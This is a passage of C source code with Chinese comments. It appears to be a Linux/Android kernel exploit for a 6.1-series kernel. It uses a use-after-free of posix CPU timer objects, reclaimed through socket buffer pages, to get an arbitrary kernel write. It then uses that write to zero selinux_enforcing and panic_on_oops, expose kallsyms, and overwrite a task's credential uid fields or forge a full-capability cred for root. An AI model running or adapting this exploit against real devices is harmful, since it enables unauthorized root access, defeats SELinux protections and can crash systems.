            if (foreign) {
                STAGE_LOG("pfn=%#" PRIx64 " 被别的进程先分配到（pid 不匹配），"
                          "本轮 pattern 没进页", g_rc_base);
                stolen = 1;
                break;
            }
            if (drain_ok && g_rc_writes == before) stop = 1;
        }
    }

    write_file(TRACE "/tracing_on", "0\n");
    clock_gettime(CLOCK_MONOTONIC, &now);
    ms = (now.tv_sec - start.tv_sec) * 1000 + (now.tv_nsec - start.tv_nsec) / 1000000;
    if (hit) {
        STAGE_LOG("命中 pfn=%#" PRIx64 " order=%d gfp_account=%d",
                  g_rc_base, a_order, a_acct);
    } else if (stolen) {
        STAGE_LOG("目标块 pfn=%#" PRIx64 " 被别人用掉（order=%d gfp_account=%d，"
                  "不是 skb 数据页）：pattern 没进页，本轮放弃",
                  g_rc_base, a_order, a_acct);
    }
    STAGE_LOG("writes=%d hit=%d stolen=%d 用时=%ldms free=%d",
              g_rc_writes, hit, stolen, ms,
              g_verbose >= 1 ? trace_seen_free(g_rc_base) : -1);
    quiet_reclaim_trace();
    munmap(g_rc_pat, 8192);
    g_rc_pat = NULL;
    g_rc_live = 0;
    if (!hit) close_stream();
    if (stolen) return -2;
    return hit ? 0 : -1;
}

/* ==========================================================================
 * [6] one_uaf(target) —— 单次利用原语
 * 一次调用 = 一次完整的「制造 UAF → 取 victim → 回填 → 完成一次内核写」。
 * SELinux 与 cred 两个阶段都是循环调用它，只是 target 与回填形态不同。
 * ========================================================================== */
/* 等 child 变僵尸但不回收（WNOWAIT），返回 si_code；0=超时。 */
static int wait_zombie(pid_t child, int *status_out)
{
    for (int i = 0; i < 400; i++) {
        siginfo_t info;
        struct timespec nap = { .tv_nsec = 50000000 };
        memset(&info, 0, sizeof(info));
        if (waitid(P_PID, (id_t)child, &info, WEXITED | WNOHANG | WNOWAIT)) return -1;
        if (info.si_pid == child) { *status_out = info.si_status; return info.si_code; }
        nanosleep(&nap, NULL);
    }
    return 0;
}

static int one_uaf(uint64_t target)
{
    struct timespec c0, c1;
    long cms;
    pid_t child;
    int code, status = 0;
    uint64_t victim = 0;
    int nptr = 0;
    clock_gettime(CLOCK_MONOTONIC, &c0);

    atomic_store_explicit(&g_go, 0, memory_order_relaxed);
    atomic_store_explicit(&g_stop, 0, memory_order_relaxed);
    atomic_store_explicit(&g_lockers, 0, memory_order_relaxed);
    atomic_store_explicit(&g_exec_tid, 0, memory_order_relaxed);
    atomic_store_explicit(&ipc->phase, 0, memory_order_relaxed);
    ipc->nhelpers = 0;

    child = fork();
    if (child < 0) return -1;
    if (child == 0) {
        /* 脱离前台进程组：终端 Ctrl+C 打的是整个前台组，child 此刻正握着
         * phase 4 的定时器，被 SIGINT 提前打死会让 8KB 块在错误的时刻
         * 归还，回填窗口整个错位。 */
        setpgid(0, 0);
        if (g_wake[0] >= 0) close(g_wake[0]);
        if (g_wake[1] >= 0) close(g_wake[1]);
        if (g_report[0] >= 0) close(g_report[0]);
        if (g_report[1] >= 0) close(g_report[1]);
        child_race();
    }
    if (wait_phase(1)) {
        kill(child, SIGKILL); stop_helpers(); waitpid(child, NULL, 0);
        return -1;
    }
    if (write_file(TRACE "/buffer_size_kb", "16384\n") ||
        arm_kmem_cache_alloc() || trace_off_on()) {
        kill(child, SIGKILL); stop_helpers(); return -1;
    }
    atomic_store_explicit(&ipc->phase, 2, memory_order_release);
    if (wait_phase(3)) {                       /* 2048 个 timer 已创建 */
        write_file(TRACE "/tracing_on", "0\n");
        kill(child, SIGKILL); stop_helpers(); waitpid(child, NULL, 0);
        return -1;
    }
    write_file(TRACE "/tracing_on", "0\n");
    if (collect_nth(1024, &nptr, &victim) || nptr < 1500) {
        STAGE_LOG("collect_nth 失败 nptr=%d victim=%#" PRIx64
                  "（不是回填未命中，是 k_itimer 记录没抓够）", nptr, victim);
        kill(child, SIGKILL); stop_helpers(); waitpid(child, NULL, 0);
        return -1;
    }
    disarm_kmem_cache_alloc();
    /* g_cred_kva is set by build_stream_pattern(): the cred no longer sits at
     * victim+P.kitimer_node, that address must stay a valid (zeroed) rb_node. */
    /* 顺序很重要：先武装回填（pattern / socket / 页事件），再放行 phase 4。
     * phase 4 会触发 execve + SIGKILL，k_itimer 的 8KB slab 块就在那一刻
     * 归还 buddy；晚几百微秒动手，块就被内核自己的 order-0 分配劈开了。 */
    if (reclaim_arm(victim, target)) {
        stop_helpers();
        kill(child, SIGKILL); waitpid(child, NULL, 0);
        STAGE_LOG("回填准备失败（pattern/socket/页事件），本轮不执行写原语");
        return -1;
    }
    crit_hold();
    atomic_store_explicit(&ipc->phase, 4, memory_order_release);
    {
        int rc = reclaim_write(child);
        if (rc) {
            stop_helpers();
            clock_gettime(CLOCK_MONOTONIC, &c1);
            cms = (c1.tv_sec - c0.tv_sec) * 1000 + (c1.tv_nsec - c0.tv_nsec) / 1000000;
            /* 这一步不能 reap，miss 也不行。
             *
             * child 既然已经变成僵尸，说明 exit_itimers() 已经跑完，
             * victim 的 8KB 块归还了 buddy；但 signal->posix_cputimers
             * 那棵树的根仍然指着这个已释放的 k_itimer 节点。pattern 没
             * 进页时，reap 就是 release_task -> posix_cpu_timers_exit ->
             * timerqueue_del -> rb_next，读到块里残留的脏指针 ——
             * 两份 ramoops（一份是 init 收尸、一份是本进程 wait4）
             * 都是这个形状，fault 地址都是 rb_right+0x10。
             *
             * 只有 hit 的那一轮 reap 才安全：pattern 把根换成了
             * &task->cred，遍历落在我们自己写的可读页里。
             *
             * 所以失败就只留僵尸、不回收。代价是进程之后不能退出，
             * 由 finish() 兜底停住。 */
            g_poison++;
            STAGE_LOG("ms=%ld result=%s：僵尸 %d 保留不 reap（reap 会走悬垂"
                      " rb 树），Ctrl+C 保持屏蔽", cms,
                      rc == -2 ? "page_stolen"
                               : (rc == -3 ? "no_zombie" : "page_miss"),
                      (int)child);
            return -1;
        }
    }
    code = wait_zombie(child, &status);
    STAGE_LOG("child=%d code=%d status=%d", (int)child, code, status);
    /* 闸门必须在这里，不能等到 reap 之后 —— 原来那版把判定写在 waitpid
     * 后面，等于省略号：崩了就崩了，「不可信」永远是死后验尸。
     *
     * 只有「execve 和 killer 的 SIGKILL 真的撞上」这一种结局才允许 reap：
     * CLD_KILLED + SIGKILL 说明 execve 死在半路，timers 已随 exit_itimers()
     * 归还、树上的节点悬垂 —— 这正是写原语的触发条件。
     *
     * 其它结局一律不 reap：
     *   CLD_EXITED —— exec_fn 里 execve() 失败后落到 _exit(122)。定时器还
     *                 在，exit_itimers() 照样把节点从树上摘了，但 killer 没
     *                 开枪；树悬垂成什么样、有没有被别的分配覆盖，全未知。
     *   别的信号   —— 窗口没被我们控制（helper 被外部杀、Ctrl+C 漏进来）。
     *   code == 0  —— wait_zombie 超时，si_code 一个字节都没填。
     * 不 reap 的代价是僵尸留着、进程之后不能退出（见下）；收益是不再把
     * 一份窗口可疑的「命中」当成真的 —— 真机两次 rb_next panic 都这么来的。
     */
    if (code != CLD_KILLED || status != SIGKILL) {
        clock_gettime(CLOCK_MONOTONIC, &c1);
        cms = (c1.tv_sec - c0.tv_sec) * 1000 + (c1.tv_nsec - c0.tv_nsec) / 1000000;
        g_poison++;
        STAGE_LOG("ms=%ld 僵尸 %d code=%d status=%d（%s）：窗口不是被 killer 的"
                  " SIGKILL 关掉的，pattern 进没进页无法判定，僵尸保留不 reap",
                  cms, (int)child, code, status,
                  code == CLD_EXITED  ? "EXITED/1"
                  : code == CLD_DUMPED ? "DUMPED/3"
                  : code == CLD_KILLED ? "KILLED/2" : "未取到");
        log_sync();
        stop_helpers();
        close_stream();
        return -1;
    }
    /* 命中之后必须 reap —— 写原语就是在这一步执行的。
     *
     * exit_itimers() 只把 k_itimer 从 signal->posix_timers 链表摘掉、
     * 把 8KB slab 块还给 buddy；CPU timer 树里的节点仍然是悬垂的。
     * 真正遍历这棵树、执行 __rb_erase_augmented() 的是
     *     release_task -> posix_cpu_timers_exit -> cleanup_timerqueue
     *                  -> timerqueue_del -> rb_erase
     * 而 release_task 只在 wait4 回收僵尸时才跑。
     *
     * 也就是说：不 reap = rb_erase 不执行 = pattern 里那句
     * 「*(&task->cred) = cred_kva」从来没有发生，uid 一个字节都不会变。
     * 之前两版把命中路径也改成「不 reap」，等于把写原语整个关掉 ——
     * 日志上永远 hit=1，E1 永远 still uid=2000，就是这个原因。
     *
     * 代价：reap 会真的走一遍树。基址错了、节点偏移错了、或者
     * rb_leftmost 没有被 rb_erase 更新，这里都会 oops。现在
     * page_offset 已实测校正（0xffffff7fc0000000），按正确假设走；
     * 若仍崩，把 oops 的 pc/lr/fault 发出来，说明 pattern 还差一项。 */
    if (waitpid(child, &status, 0) < 0) {
        STAGE_LOG("reap 失败 errno=%d，本轮结果作废", errno);
        close_stream();
        crit_release();
        return -1;
    }
    /* 悬垂 rb_node 是在 waitpid 里被走完的：页留在 skb 里直到 reap 结束，
     * pattern 才是完整可信的，所以 close_stream 放在 reap 之后。 */
    if (g_pin_want) {
        g_pin_want = 0;
        pin_stream_mask();
    }
    close_stream();
    crit_release();
    clock_gettime(CLOCK_MONOTONIC, &c1);
    cms = (c1.tv_sec - c0.tv_sec) * 1000 + (c1.tv_nsec - c0.tv_nsec) / 1000000;
    /* 兜底一致性检查：reap 之前已经确认 si_code==CLD_KILLED 且 si_status
     * ==SIGKILL，这里只核对 wait4 打包出来的 status 与之一致 —— 两者是同
     * 一个事件的不同编码，正常必须吻合。不吻合说明这个僵尸在窗口里被别
     * 人动过（或者 waitid 报的是另一个任务），写到底有没有执行存疑。 */
    if (!WIFSIGNALED(status) || WTERMSIG(status) != SIGKILL) {
        STAGE_LOG("ms=%ld 回收状态与预判不一致（status=%d）：写是否执行存疑",
                  cms, status);
        log_sync();
        stop_helpers();
        return -1;
    }
    STAGE_LOG("ms=%ld result=ok 写原语已执行（rb_erase 走完，僵尸已正常回收）",
              cms);
    log_sync();
    stop_helpers();
    return 0;
}

/* ==========================================================================
 * [7] 关闭 SELinux
 * target = slide_addr(selinux_link) - 7：写原语把 selinux_enforcing 清零。
 * 每轮开头先读 /sys/fs/selinux/enforce，== '0' 立刻停止 —— 已经是 Permissive
 * 就不会再重复写 0。-7 是实测得到的对齐偏移。
 * 每轮都回读 enforce 确认，读不到就继续写，最多 12 轮。
 * ========================================================================== */
static int read_enforce_is_permissive(void)
{
    char c = 0;
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        int e = errno;
        LOG_V1("[selinux] 打不开 /sys/fs/selinux/enforce errno=%d (%s)",
               e, strerror(e));
        /* 用保存的 e：clog_line 内部可能改 errno，不能用活值 */
        STAGE_LOG("读取 enforce 失败 errno=%d", e);
        return 0;
    }
    {
        ssize_t r = read(fd, &c, 1);
        (void)r;
    }
    close(fd);
    LOG_V1("[selinux] enforce=%c -> %s", c ? c : '?',
           c == '0' ? "Permissive" : "Enforcing");
    STAGE_LOG("enforce=%c", c ? c : '?');
    return c == '0';
}

/* 写原语前最后一道闸：target 必须 = selinux_link + 合理 slide。
 * 校准 A 的众数偶尔会取到噪声 call_site，解出上百 GiB 的 slide；此时
 * target 落在 vmalloc/无效区，内核在 exit_itimers() 里对悬垂 rb_node 做的
 * 那次指针写就会写到野地址 -> panic -> 设备重启。宁可拒绝执行也不要盲写。 */
static int selinux_target_ok(uint64_t sel)
{
    uint64_t want = sel + 7;                 /* 还原 selinux_enforcing 地址 */
    if (want < P.selinux_link) return 0;
    return slide_in_window(want - P.selinux_link);
}

static int stage_d_disable_selinux(void)
{
    uint64_t sel = slide_addr(P.selinux_link) - 7;

    if (!selinux_target_ok(sel)) {
        LOG_ERR("[selinux] 目标地址不可信，拒绝执行写原语："
                "selinux_link=%#" PRIx64 " target=%#" PRIx64
                " slide=%#" PRIx64 " 窗口=[%#" PRIx64 ", %#" PRIx64 "]。"
                "请核对 C98260_SLIDE 与 target.h 是否匹配本次内核。",
                P.selinux_link, sel, g_slide,
                (uint64_t)GK_SLIDE_MIN, (uint64_t)GK_SLIDE_MAX);
        disarm_all();
        return -2;                        /* 致命：继续只会写坏内核 */
    }

    for (int i = 1; i <= 12; i++) {
        if (read_enforce_is_permissive()) {
            STAGE_LOG("已确认 Permissive（第 %d/12 次）", i);
            if (g_selinux_only) {
                /* 目标达成：不进 cred 改写循环、不 fork rootd。
                 * 本模式没有伪造 cred 持有者，可直接退出。 */
                STAGE_LOG("仅关闭 SELinux 模式：在改写 cred 之前停止");
                /* 协议行：调用方据此报「SELinux is permissive」。 */
                marker("C98260_SELINUX_ONLY_DONE=1");
                log_sync(); disarm_all();
                return 0;   /* 用特殊返回码通知 main 提前收尾 */
            }
            return 1;
        }
        STAGE_LOG("第 %d/12 次尝试 target=%#" PRIx64, i, sel);
        if (!one_uaf(sel)) (void)read_enforce_is_permissive();
    }
    if (g_selinux_only) {
        STAGE_LOG("仅关闭 SELinux：12 次后仍为 Enforcing，中止");
        disarm_all();
        return 7;
    }
    STAGE_LOG("12 轮结束，未显式确认 Permissive（后续 stage 仍会继续）");
    return 1;
}

/* ==========================================================================
 * [8] 伪造 cred 提权 + 验证
 * ========================================================================== */
/* 读子进程的 CapEff，用来区分「残血 root」与「完整 root」 */
static uint64_t read_cap_eff(pid_t pid)
{
    char path[64], line[256];
    uint64_t v = 0;
    FILE *f;
    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    f = fopen(path, "r");
    if (!f) return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "CapEff:", 7)) {
            unsigned long long t = 0;
            if (sscanf(line + 7, "%llx", &t) == 1) v = (uint64_t)t;
            break;
        }
    }
    fclose(f);
    return v;
}

static int sysctl_read_int(const char *path, int *out);   /* 见 §sysctl_read_int */

/*
 * 关掉 panic_on_oops。
 *
 * 首选写原语直接清 .data：不需要 uid=0、不需要 capability，SELinux 也拦
 * 不住——它根本不经过 VFS。写 0 走 __rb_erase_augmented() 的 pc==0 分支，
 * __rb_change_child() 以 parent==NULL 收尾，不会给红黑树留下假父节点。
 *
 * 代价是消耗一次 one_uaf（留一个 --exec-hold 守墓进程）。放在 stage_c
 * 之前做，后面任何 oops 都只杀当前 task，不再整机 panic。
 */
static void defuse_panic(void)
{
    if (g_panic_defused)
        return;
    if (!P.panic_link) {
        STAGE_LOG("编译表 %s 不带 panic_on_oops 符号，跳过写原语", TARGET_RELEASE);
        return;
    }
    if (!g_slide_known) {
        /* slide 未知时链接地址会指错页，写 0 可能撞坏别的数据 */
        STAGE_LOG("slide 未知，跳过 panic_on_oops 写原语");
        return;
    }
    uint64_t addr = slide_addr(P.panic_link);

    for (int i = 1; i <= 3 && !g_panic_defused; i++) {
        int rc = one_uaf(addr);
        int v = -1;
        int e = sysctl_read_int("/proc/sys/kernel/panic_on_oops", &v);
        /* 写原语自报「命中」只看回填页有没有被占住，判不了内核里那次写。
         * panic_on_oops 是 0444，直接回读才是事实。 */
        if (v == 0) {
            g_panic_defused = 1;
            STAGE_LOG("panic_on_oops=0 addr=%#" PRIx64 "（第 %d 轮，回读确认）",
                      addr, i);
            /* 8 字节槽写零，相邻的 panic_timeout 也一起归零 = panic 后不重启。
             * 这里先说明，E2 的 uid=0 子进程会把它设回来。 */
            if (g_panic_timeout > 0)
                STAGE_LOG("同一槽的 panic_timeout 已被连带清 0，E2 会设回 %d 秒",
                          g_panic_timeout);
            else
                STAGE_LOG("同一槽的 panic_timeout 已被连带清 0：panic 后不会自动重启");
        } else if (rc == 0) {
            /* 回读不可用（多数是权限：主进程还是 uid 2000，这个文件可能是
             * 0600 root）时不能当成功 —— 之前就是在这里把「没关上」记成
             * 「已关闭」，后面 stage D 一出 oops 直接整机 panic。 */
            STAGE_LOG("panic_on_oops 写原语报告命中 addr=%#" PRIx64
                      "（第 %d 轮），但回读不可用 errno=%d：不算数，"
                      "交给 E2 的 uid=0 子进程确认", addr, i, e);
            break;      /* 已经烧了一轮 UAF，不重复；等 E2 回读 */
        } else {
            STAGE_LOG("panic_on_oops 第 %d/3 轮未确认（回读=%d errno=%d）", i, v, e);
        }
    }
    if (!g_panic_defused)
        STAGE_LOG("panic_on_oops 尚未确认关闭：此后的任何 oops 都可能整机 panic，"
                  "E2 会由 uid=0 的子进程再写一次并回读");
}

/*
 * 回退路径：残血 root（euid=0、CapEff=0）已就位时写 sysctl。
 * panic_on_oops 的 handler 是 proc_dointvec，不像 kptr_restrict 的
 * proc_dointvec_minmax_sysadmin 那样要求 CAP_SYS_ADMIN。
 */
static void defuse_panic_sysctl(void)
{
    int fd, v = -1;

    if (g_panic_defused)
        return;
    fd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (fd < 0) {
        STAGE_LOG("panic_on_oops 打开失败 errno=%d", errno);
        return;
    }
    if (write(fd, "0\n", 2) != 2) {
        STAGE_LOG("panic_on_oops 写入失败 errno=%d", errno);
    } else if (sysctl_read_int("/proc/sys/kernel/panic_on_oops", &v) == 0 && v == 0) {
        g_panic_defused = 1;
        STAGE_LOG("panic_on_oops=0（回读确认），oops 不再整机 panic");
    } else {
        STAGE_LOG("panic_on_oops 写入返回成功但回读=%d，按未关闭处理", v);
    }
    close(fd);
}

/* ==========================================================================
 * [E2.5] 暴露 /proc/kallsyms
 *
 * 6.1.134 的 kallsyms_show_value()（反汇编 0xffffffc0089eb110，被
 * kallsyms_open 以 file->f_cred 内联调用）实际是三分支：
 *
 *   kptr_restrict >= 2  -> 0（谁都看不到，包括 full-cap root）
 *   kptr_restrict == 1  -> capable(CAP_SYSLOG)
 *   kptr_restrict == 0  -> perf_event_paranoid < 2 ? 1 : capable(CAP_SYSLOG)
 *
 * 所以「只把 kptr_restrict 写成 0」并不等于放行：Android 默认
 * perf_event_paranoid=3，会 fallthrough 到 CAP_SYSLOG；残血 root 的
 * CapEff=0 没有 CAP_SYSLOG，仍然读不到。必须把 paranoid 压到 <=1。
 *
 * 两条路径：
 *   官方 sysctl —— 残血 root（euid=0）对 0644/root 文件有 owner 写权限，
 *     test_perm 只看 euid 和 mode；perf_event_paranoid 的 handler 是普通
 *     proc_dointvec_minmax，能写。kptr_restrict 的 handler 是 Android 定制
 *     proc_dointvec_minmax_sysadmin，要求 CAP_SYS_ADMIN，残血 root 写不动。
 *   写原语 —— 8 字节写零，两个地址都按 8 字节槽安全落位（见宏注释）。
 *
 * 注意 f_cred 语义：可见性在 open("/proc/kallsyms") 那一刻决定，之前
 * 打开的 fd 不会因为后来提权而解除遮蔽——必须重新 open 才能验证。
 * ========================================================================== */
static int sysctl_read_int(const char *path, int *out)
{
    char b[32];
    ssize_t n;
    int fd = open(path, O_RDONLY);

    if (fd < 0) return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0) return -1;
    b[n] = 0;
    *out = atoi(b);
    return 0;
}

static int sysctl_write_int(const char *path, int v)
{
    char b[16];
    int fd, n = snprintf(b, sizeof(b), "%d\n", v);

    fd = open(path, O_WRONLY);
    if (fd < 0) return -1;
    if (write(fd, b, (size_t)n) != n) { close(fd); return -1; }
    close(fd);
    return 0;
}

/* 只读快照：panic 相关开关的真实值。
 *
 * 为什么需要这一行日志：panic_on_oops 能管的只有 die() 的第三个分支——
 *   if (in_interrupt())  panic("Fatal exception in interrupt");
 *   if (panic_on_oops)   panic("Fatal exception");
 * 第一句在第二句前面，中断/软中断上下文里的 oops 无条件 panic，开关根本
 * 没机会被求值。而坏 cred 页是在 put_cred_rcu()（RCU 软中断）里交给
 * kmem_cache_free() 的；这台机器 CONFIG_DEBUG_LIST=y 且
 * CONFIG_BUG_ON_DATA_CORRUPTION=y，链表一坏就是 BUG() -> die() ->
 * in_interrupt() -> 整机 panic，panic_on_oops=0 完全无效。
 *
 * 另有一批 panic() 压根不经过 die()：put_cred_rcu() 里 usage != 0 的
 * "CRED: ..."、panic_on_warn、panic_on_taint、softlockup/hung_task/
 * rcu_stall。这些都不是 panic_on_oops 能关的。
 *
 * 所以崩之前留一行现场值，事后对着 ramoops 里 "Kernel panic - not
 * syncing:" 那一行，才能判断到底是哪个开关干的。一个字节都不写。 */
/*
 * 把 /proc/sys/kernel/panic（panic_timeout）设成 g_panic_timeout。
 *
 * 为什么不能顺手用写原语：一次 one_uaf 只能 store 一个 0 或一个合法的
 * rb_node 地址，写常数会让 rb_next 沿假 parent 解引用野地址。而这里要的
 * 恰恰是 10 这种小常数，所以只能走 sysctl。
 *
 * sysctl 这条路需要 euid=0：完整链里由 E2 的 cred_child(uid=0) 写并回读
 * （bit 8）；主进程(uid 2000) 只在收尾时补写一次。
 *
 * 返回值：0=已就绪；-1=要改但没改成。
 */
static int panic_timeout_apply(const char *who)
{
    int cur = -1, v = -1;

    if (sysctl_read_int("/proc/sys/kernel/panic", &cur) == 0 &&
        cur == g_panic_timeout) {
        g_panic_timeout_ok = 1;
        STAGE_LOG("panic_timeout=%d 已就绪（%s）：panic 后自动重启", cur, who);
        return 0;
    }
    if (sysctl_write_int("/proc/sys/kernel/panic", g_panic_timeout) == 0 &&
        sysctl_read_int("/proc/sys/kernel/panic", &v) == 0 &&
        v == g_panic_timeout) {
        g_panic_timeout_ok = 1;
        STAGE_LOG("panic_timeout=%d（%s 写入并回读确认）：panic 后自动重启", v, who);
        return 0;
    }
    STAGE_LOG("panic_timeout 当前=%d，写 %d 失败（%s 不是 uid=0）："
              "panic 后会停在那里", cur, g_panic_timeout, who);
    return -1;
}

/* ==========================================================================
 * [E0] 写零直通车
 *
 * 只做一件事：把 0 写到给定地址。用于「不跑整条链、只想关掉某个开关」
 * 的场景（kptr_restrict / perf_event_paranoid / panic_on_oops / 自定义）。
 *
 * 前提：slide 与 page_offset 已就位（stage_a / stage_b 跑过，或命令行给）。
 * one_uaf() 的地址换算依赖 P.page_offset，链接地址还要 g_slide。
 * 每次 poke 都烧一个 UAF 并留一个守墓进程——树已脏，收尸必 oops。
 * ========================================================================== */
static int poke_add(uint64_t addr, int kind, const char *why)
{
    if (g_npoke >= MAX_POKES) return -1;
    g_pokes[g_npoke].addr = addr;
    g_pokes[g_npoke].kind = kind;
    g_pokes[g_npoke].why = why;
    g_npoke++;
    return 0;
}

/* 把一条目标展开成「运行时地址 + 来源说明」。
 * 只支持命令行绝对地址 / 链接地址两类。 */
static int poke_resolve(const struct poke_ent *e, uint64_t *out, const char **src)
{
    switch (e->kind) {
    case POKE_ABS:
        *out = e->addr;
        *src = "绝对地址";
        return 0;
    case POKE_LINK:
        *out = slide_addr(e->addr);
        *src = "链接地址+slide";
        return 0;
    default:
        *src = "目标类型未知";
        return -1;
    }
}

static int run_pokes(void)
{
    int fail = 0;

    for (int i = 0; i < g_npoke; i++) {
        uint64_t a = 0;
        const char *src = "";
        int ok = 0;

        /* 链接地址要 slide */
        if (g_pokes[i].kind != POKE_ABS && !g_slide_known) {
            STAGE_LOG("poke[%d] %s 需要 slide，跳过（给 --slide 或先跑校准 A）",
                      i, g_pokes[i].why);
            fail = 1;
            continue;
        }
        if (poke_resolve(&g_pokes[i], &a, &src)) {
            STAGE_LOG("poke[%d] %s 跳过：%s", i, g_pokes[i].why,
                      (src && *src) ? src : "目标未知");
            fail = 1;
            continue;
        }

        STAGE_LOG("poke[%d] %s addr=%#" PRIx64 "（%s）", i, g_pokes[i].why, a, src);
        log_sync();
        for (int r = 1; r <= g_poke_retry && !ok; r++) {
            int rc = one_uaf(a);
            if (rc == 0) {
                ok = 1;
            } else {
                STAGE_LOG("poke[%d] 第 %d/%d 轮写原语未确认命中", i, r, g_poke_retry);
            }
        }
        STAGE_LOG("poke[%d] %s %s", i, g_pokes[i].why, ok ? "命中" : "失败");
        if (!ok) fail = 1;
        log_sync();
    }
    return fail;
}

static int stage_e_escalate_cred(void)
{
    int rooted = 0;
    uint64_t caps = 0;
    int e3_blocked = 0;
    int uring_e3 = g_uring_ready;
    if (!g_uring_ready && g_uring_blocked) {
        STAGE_LOG("io_uring 在 SELinux Permissive 后仍建不起来，拒绝回退旧 skb "
                  "假 cred 页（会触发 put_cred_rcu / mod_sysfs_setup panic）；"
                  "本次直接按失败返回，设备保持可用");
        return -1;
    }
    if (uring_e3)
        STAGE_LOG("E3 使用 io_uring ring 页假 cred（E1/E2 省掉，不再先清 uid）");

    /* 进 E3 前复核一次 SELinux：stage_d 的 12 轮可能只是「没确认」，
     * 不是「已关」。enforcing 下 selinux_capget/selinux_capset 会拿 blob
     * 里的 sid 查策略 —— sid=1 只保证 sid 在 sidtab 里，不保证策略里有
     * allow kernel kernel:process { getcap setcap }。没有就是 errno=13
     * (EACCES)。
     *
     * 确认不了就不再进 E3（除非显式 --force-e3）：
     * 白烧 4 轮 plant，每轮留一个悬垂僵尸，僵尸一多 finish()
     * 就永久 pause，设备必须重启；而且 task->cred 被改成验证不了的页，
     * 比停在残血 root 更糟。E1 的写 0 路径不受影响，残血 root 照拿。 */
    if (read_enforce_is_permissive()) {
        STAGE_LOG("E3 前复核：SELinux=Permissive");
    } else if (g_force_e3) {
        STAGE_LOG("E3 前复核：SELinux 非 Permissive，但已 --force-e3 —— "
                  "仍进 E3，capget/capset 可能 errno=13");
    } else {
        e3_blocked = 1;
        STAGE_LOG("E3 前复核：SELinux 仍非 Permissive —— E3 会被拦下"
                  "（E1 的残血 root 保留）");
    }

    /*
     * 顺序：先残血 root，再关 panic_on_oops，最后补 caps。
     *
     * 不先做 full-cap 的原因：写原语每次都会把承载 timer 的 task 的
     * timerqueue 红黑树改坏（root->rb_node 被写成 &task->cred 或页内
     * 假节点）。守墓进程能挡住清理，但它一旦被 OOM/SIGKILL 杀掉，
     * oops 会落在 release_task 里——那里同时持有 tasklist_lock（写）
     * 和 sighand->siglock，panic 与否都会死锁。所以先用最可靠的
     * 写 0 路径拿到 euid=0（拿到的是 cred_child，主进程的 cap 留到 E3），
     * 再让这个 uid=0 的子进程把 panic_on_oops 关掉兜底。
     */

    if (!uring_e3) {
    /* [E1] 写 0 清 cred_child 的 uid/euid/fsuid：只改 cred 结构体，
     * 不换 task->cred 指针。
     *
     * 判定的对象必须是 cred_child，不是主进程：capset 是在子进程里跑的，
     * prepare_creds() 分配、commit_creds() 装上去的都是子进程的 cred。
     * 主进程仍持 fork 时共享的旧 cred，写完之后 getuid() 仍是 2000。 */
    for (int attempt = 1; attempt <= 6 && !rooted; attempt++) {
        uint64_t cred = 0;
        uint32_t cu = ~0u, ce = ~0u;
        STAGE_LOG("E1 第 %d/6 轮：泄漏 cred 地址", attempt);
        if (leak_cred_addr(&cred)) { STAGE_LOG("泄漏失败，重试"); continue; }
        /* E1 标题只说明「泄露地址」，但紧接着就跑写原语清零 uid/euid/fsuid
         * 拿到残血 root —— 这里补一行独立步骤，把「获取root」标出来。 */
        STAGE_LOG("E2 第 %d/6 轮：获取root", attempt);
        STAGE_LOG("cred=%#" PRIx64 "（cred_child 的），清零 uid/euid/fsuid", cred);
        log_sync();
        /* 三次写原语里任意一次返回 -1，都意味着「那一处 uid 到底有没有被清零」
         * 不可知（闸门拦下没 reap、页没命中、回收异常）。旧代码只 STAGE_LOG
         * 一行就继续，随后仍去读 cred_child_uid 并可能因为读到历史值而判
         * rooted=1 —— 把一次未验证的命中当成提权成功。改成计数：任一 miss
         * 直接跳过本轮判定，交给下一轮重试。 */
        int miss = 0;
        miss += one_uaf(cred + P.cred_uid)      ? 1 : 0;
        miss += one_uaf(cred + P.cred_uid + 16) ? 1 : 0;
        miss += one_uaf(cred + P.cred_uid + 24) ? 1 : 0;
        if (miss) {
            STAGE_LOG("写 cred 有 %d/3 次未确认命中，本轮结果不可信，不判 rooted", miss);
            continue;
        }
        if (cred_child_uid(&cu, &ce) == 0 && cu == 0 && ce == 0) {
            rooted = 1;
        } else {
            STAGE_LOG("cred_child still uid=%u euid=%u（本轮写到的可能不是它的 cred）",
                      (unsigned)cu, (unsigned)ce);
        }
    }
    if (!rooted) {
        STAGE_LOG("6 轮未能清零 cred_child 的 uid/euid，提权失败");
        return -1;
    }
    caps = read_cap_eff(getpid());
    STAGE_LOG_OK("已经为残血root");

    /* [E2] 主进程此时还没 root，三个 sysctl 交给 uid=0 的 cred_child 代写：
     * 它们都是 0644 root，DAC 就够，不需要 cap。主进程自己写只会 EACCES，
     * 而 panic_on_oops 必须在这一步关掉——E3 写坏 rbtree 之后才关就晚了。 */
    if (!caps) {
        int rb_panic = -1, rb_pt = -1;
        int src = cred_child_sysctl(&rb_panic, &rb_pt);
        if (src < 0) {
            STAGE_LOG("cred_child 代写 sysctl 失败，改由主进程试");
            defuse_panic_sysctl();
        } else {
            if (rb_panic == 0) {
                g_panic_defused = 1;
            } else if (!(src & 1)) {
                /* 写进去但读不回来：宁可当没关，E3 之前必须说清楚 */
                STAGE_LOG("panic_on_oops 写成功但回读不到（=%d），按未关闭处理："
                          "E3 之后任何 oops 都会整机 panic", rb_panic);
            }
            /* panic_timeout：写原语把它清 0 了，这里补回来，系统才会自己重启 */
            if (g_panic_timeout > 0) {
                if (rb_pt == g_panic_timeout) {
                    g_panic_timeout_ok = 1;
                } else if (src & 8) {
                    STAGE_LOG("panic_timeout 写入失败（rc 位 8，回读=%d）："
                              "panic 后会停在那里", rb_pt);
                } else {
                    STAGE_LOG("panic_timeout 写成功但回读=%d（期望 %d），按未生效处理",
                              rb_pt, g_panic_timeout);
                }
            }
        }
    }

    if (!g_panic_defused)
        STAGE_LOG("警告：panic_on_oops 仍未确认关闭；本机 CONFIG_PANIC_ON_OOPS=y，"
                  "E3 的第一次 oops 就会整机 panic（且这只覆盖进程上下文的 die）");
    } else {
        /* io_uring 假 cred 本身就是 uid=0 + FULLCAP：不需要先做三次写 0
         * 拿残血 root，也不需要 E2 让子进程代写 sysctl（panic_on_oops 已在
         * main 的 defuse_panic 尝试过；没成功的话 settle 后由正规 cred 子
         * 进程补写）。整个提权只剩下一轮 E3 写原语。 */
